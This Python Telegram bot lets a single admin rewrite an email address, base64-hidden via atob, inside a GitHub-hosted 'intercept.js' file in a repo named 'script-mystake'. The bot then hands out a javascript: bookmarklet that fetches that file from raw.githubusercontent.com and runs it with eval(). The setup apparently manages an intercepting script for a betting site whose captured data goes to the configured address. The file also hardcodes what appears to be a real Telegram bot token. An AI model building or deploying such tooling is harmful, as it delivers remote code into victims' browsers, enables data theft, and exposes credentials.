import subprocess
import sys
import importlib
import re
import base64
import json
import os

# ===== AUTO INSTALL DEPENDENCIES =====
REQUIRED_PACKAGES = {
    "requests": "requests",
    "telegram": "python-telegram-bot",
}

def install_missing_packages():
    """كيتحقق من المكاتب وكيصبّط اللي ناقص تلقائياً"""
    for module_name, pip_name in REQUIRED_PACKAGES.items():
        try:
            importlib.import_module(module_name)
        except ImportError:
            print(f"⏳ {pip_name} ماكانش مثبت، جاري التثبيت...")
            try:
                subprocess.check_call(
                    [sys.executable, "-m", "pip", "install", "--upgrade", pip_name],
                    stdout=subprocess.DEVNULL,
                    stderr=subprocess.STDOUT,
                )
                print(f"✅ {pip_name} تثبت بنجاح")
                importlib.invalidate_caches()
                importlib.import_module(module_name)
            except subprocess.CalledProcessError as e:
                print(f"❌ فشل تثبيت {pip_name}: {e}")
                sys.exit(1)

install_missing_packages()

# ===== IMPORTS =====
import requests
from telegram import Update
from telegram.ext import (
    Application, CommandHandler,
    MessageHandler, ContextTypes, filters
)

# ===== CONFIGURATION =====
BOT_TOKEN = "8535205287:AAGT-kBBD5bcWZuIofchg2KcEEM8_fG6y6w" # ⚠️ بدلو دابا!
GITHUB_USERNAME = "anashamza159"
ADMIN_ID = 8135760174

REPO = "script-mystake"
BRANCH = "main"
FILE_PATH = "intercept.js"

API = f"https://api.github.com/repos/{GITHUB_USERNAME}/{REPO}/contents/{FILE_PATH}"
CONFIG_FILE = "config.json"

waiting = set()

# ===== TOKEN MANAGEMENT =====
def load_token():
    """كيقرا التوكن من الملف يلا كان"""
    if os.path.exists(CONFIG_FILE):
        try:
            with open(CONFIG_FILE, "r") as f:
                return json.load(f).get("github_token")
        except Exception:
            return None
    return None

def save_token(token):
    """كيحفظ التوكن فـ الملف"""
    with open(CONFIG_FILE, "w") as f:
        json.dump({"github_token": token}, f)

# ✅ كنقراو التوكن من الملف
GITHUB_TOKEN = load_token()

def github_headers():
    return {
        "Authorization": f"Bearer {GITHUB_TOKEN}",
        "Accept": "application/vnd.github+json"
    }

def escape_md(text):
    """دالة باش نهربو الرموز الخاصة فـ تيليجرام MarkdownV2"""
    escape_chars = r'_*[]()~`>#+-=|{}.!\\'
    return ''.join(f'\\{char}' if char in escape_chars else char for char in text)

# ===== BOT COMMANDS =====

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != ADMIN_ID:
        return
    
    if not GITHUB_TOKEN:
        await update.message.reply_text(
            "⚠️ البوت مازال ما تسجلش التوكن ديال GitHub!\n\n"
            "صيفط هاد الأمر:\n"
            "`/settoken ghp_xxxxxxxxxxxxxxxxxxxx`",
            parse_mode='MarkdownV2'
        )
        return

    await update.message.reply_text(
        "🤖 GitHub Email Editor\n\n"
        "أرسل الإيميل الجديد مباشرة هنا لتغييره في الملف، أو استعمل:\n"
        "/setemail لتغيير الإيميل.\n"
        "/settoken لتغيير توكن GitHub."
    )

async def settoken(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != ADMIN_ID:
        return
    
    if not context.args:
        await update.message.reply_text("📌 استعمل: `/settoken ghp_xxxxxxxxxxxx`", parse_mode='Markdown')
        return
    
    token = context.args[0].strip()
    
    if not token.startswith("ghp_"):
        await update.message.reply_text("❌ التوكن خاصو يبدا بـ `ghp_`", parse_mode='Markdown')
        return
    
    # نحفظو التوكن
    save_token(token)
    
    # نحدثو المتغير العام
    global GITHUB_TOKEN
    GITHUB_TOKEN = token
    
    # نمسحو الرسالة اللي فيها التوكن باش ماتبقاش فـ الشات
    try:
        await update.message.delete()
    except Exception:
        pass
    
    await update.message.reply_text(
        "✅ التوكن تسجل بنجاح!\n"
        "🔒 الرسالة اللي فيها التوكن تمسحات.\n"
        "دابا تقدر تستعمل البوت عادي."
    )

async def setemail(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != ADMIN_ID:
        return
    
    if not GITHUB_TOKEN:
        await update.message.reply_text("⚠️ خاصك تسجل التوكن الأول بـ `/settoken ghp_xxxxx`", parse_mode='Markdown')
        return
        
    waiting.add(update.effective_user.id)
    await update.message.reply_text("📧 صيفط الإيميل الجديد:")

async def handle_email(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if user_id != ADMIN_ID or user_id not in waiting:
        return

    email = update.message.text.strip()
    
    # التحقق من صحة الإيميل
    if not re.fullmatch(r"[^@\s]+@[^@\s]+\.[^@\s]+", email):
        await update.message.reply_text("❌ الإيميل غير صالح.")
        return

    waiting.discard(user_id)
    await update.message.reply_text("⏳ جاري التعديل فـ GitHub...")

    try:
        # 1. جلب الملف من GitHub
        response = requests.get(API, headers=github_headers(), timeout=20)
        
        # يلا كان التوكن خايب ولا منتهي الصلاحية
        if response.status_code == 401:
            await update.message.reply_text(
                "❌ التوكن ديال GitHub ماشي صالح (401 Unauthorized).\n"
                "صيفط توكن جديد بـ `/settoken ghp_xxxxx`",
                parse_mode='Markdown'
            )
            return
            
        response.raise_for_status()
        data = response.json()

        b64_clean = data["content"].replace("\n", "")
        content = base64.b64decode(b64_clean).decode("utf-8")

        pattern = r'(?:const\s+E\s*=\s*"[^"]+"|atob\("[^"]+"\))'
        
        if not re.search(pattern, content):
            await update.message.reply_text(
                "❌ ما لقيتش متغير الإيميل فـ الملف.\n"
                "تأكد أن فيه `const E=\"...\"` ولا `atob(\"...\")`.",
                parse_mode='Markdown'
            )
            return

        email_b64 = base64.b64encode(email.encode()).decode()
        
        if "atob(" in content:
            new_content = re.sub(pattern, f'atob("{email_b64}")', content, count=1)
        else:
            new_content = re.sub(pattern, f'const E="{email}";', content, count=1)

        if new_content == content:
            await update.message.reply_text("ℹ️ الإيميل هو نفسه الموجود، ماكاين حتى تبديل.")
            return

        # 2. تجهيز الحفظ
        payload = {
            "message": f"Update email to {email}",
            "content": base64.b64encode(new_content.encode("utf-8")).decode("ascii"),
            "sha": data["sha"],
            "branch": BRANCH
        }

        # 3. إرسال الطلب لـ GitHub
        result = requests.put(API, headers=github_headers(), json=payload, timeout=20)
        result.raise_for_status()

        # ====== إرسال الكود لتيليجرام ======
        bookmarklet_code = f"javascript:fetch('https://raw.githubusercontent.com/{GITHUB_USERNAME}/{REPO}/{BRANCH}/{FILE_PATH}').then(r=>r.text()).then(t=>eval(t))"
        
        escaped_code = escape_md(bookmarklet_code)

        msg_text = (
            "✅ *تم تبديل الإيميل بنجاح فـ GitHub\\!*\n\n"
            f"📧 *الإيميل الجديد:* `{escape_md(email)}`\n\n"
            "👇 *هاهو الكود ديال الـ Bookmark جاهز، كليكي عليه باش يتنسخ:*\n\n"
            f"```javascript\n{bookmarklet_code}\n```"
        )

        await update.message.reply_text(
            msg_text,
            parse_mode='MarkdownV2'
        )

    except requests.exceptions.RequestException as e:
        await update.message.reply_text(f"❌ مشكل فـ GitHub: {str(e)[:200]}")
    except Exception as error:
        await update.message.reply_text(f"❌ وقع خطأ: {str(error)[:300]}")

def main():
    app = Application.builder().token(BOT_TOKEN).build()

    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("settoken", settoken))
    app.add_handler(CommandHandler("setemail", setemail))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_email))

    print("🤖 Bot is running...")
    app.run_polling()

if __name__ == "__main__":
    main()
